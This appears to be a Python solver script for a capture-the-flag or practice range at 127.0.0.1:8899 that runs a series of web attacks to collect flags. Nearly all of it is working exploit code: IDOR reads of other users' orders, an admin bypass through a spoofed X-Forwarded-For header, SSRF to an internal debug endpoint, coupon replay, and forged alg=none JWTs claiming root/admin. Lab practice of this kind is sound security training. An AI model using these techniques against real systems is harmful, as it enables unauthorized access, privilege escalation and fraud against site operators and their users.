#!/usr/bin/env python3
"""Pi flag forensics: 127.0.0.1:8899 每枚 FLAG 常量逐个实测取 raw 响应。"""
import json, base64, hmac, hashlib, urllib.request, urllib.error

BASE = "http://127.0.0.1:8899"
SECRET = b"range-demo-secret-do-not-reuse"

def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

def jwt_none(payload):
    h = b64u(json.dumps({"alg":"none","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps(payload,separators=(",",":")).encode())
    return f"{h}.{p}."

def jwt_hs256(payload):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps(payload,separators=(",",":")).encode())
    sig = b64u(hmac.new(SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"

def req(path, method="GET", token=None, body=None, headers=None):
    hdrs = dict(headers or {})
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        hdrs["Content-Type"] = "application/json"
    if token:
        hdrs["Authorization"] = f"Bearer {token}"
    r = urllib.request.Request(BASE + path, data=data, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(r, timeout=8) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, f"EXC: {e}"

def run(title, **kw):
    st, body = req(**kw)
    print(f"\n=== {title} ===\n{kw.get('method','GET')} {kw['path']} -> {st}\n{body}")
    return st, body

print("#"*70)
print("# Pi flag audit @ 127.0.0.1:8899")
print("#"*70)

# 1) 合法登录 alice 拿真 token
st, body = run("LOGIN alice", path="/api/login", method="POST", body={"username":"alice","password":"alice123"})
alice_tok = None
try: alice_tok = json.loads(body)["token"]
except Exception: pass
print("alice_token_ok=", bool(alice_tok))

# 2) IDOR: FLAG{idor_order_*}
for oid in (1,2,3):
    run(f"IDOR order {oid} (as alice)", path=f"/api/orders/{oid}", token=alice_tok)

# 3) ADMIN XFF: FLAG{auth_bypass_xff_*}
run("ADMIN via XFF 127.0.0.1", path="/admin", headers={"X-Forwarded-For":"127.0.0.1"})

# 4) SSRF: FLAG{ssrf_internal_reach_*}
run("SSRF fetch internal debug", path="/api/fetch?url=http://127.0.0.1:8899/api/internal/debug", token=alice_tok)

# 5) COUPON replay: FLAG{coupon_replay_*} —— 第二次核销才返回 proof
for i in (1,2):
    run(f"COUPON WELCOME50 redeem #{i}", path="/api/coupon/redeem", method="POST",
        token=alice_tok, body={"code":"WELCOME50"})

# 6) JWT_FLAG: FLAG{jwt_alg_none_*} —— 尝试用 alg=none 打各路由看是否某处返回
none_tok = jwt_none({"sub":"root","role":"admin","tenant":"t0"})
for path in ("/api/user/profile", "/api/orders/3", "/api/fetch?url=http://127.0.0.1:8899/api/internal/debug", "/admin"):
    run(f"JWT-none probe {path}", path=path, token=none_tok)
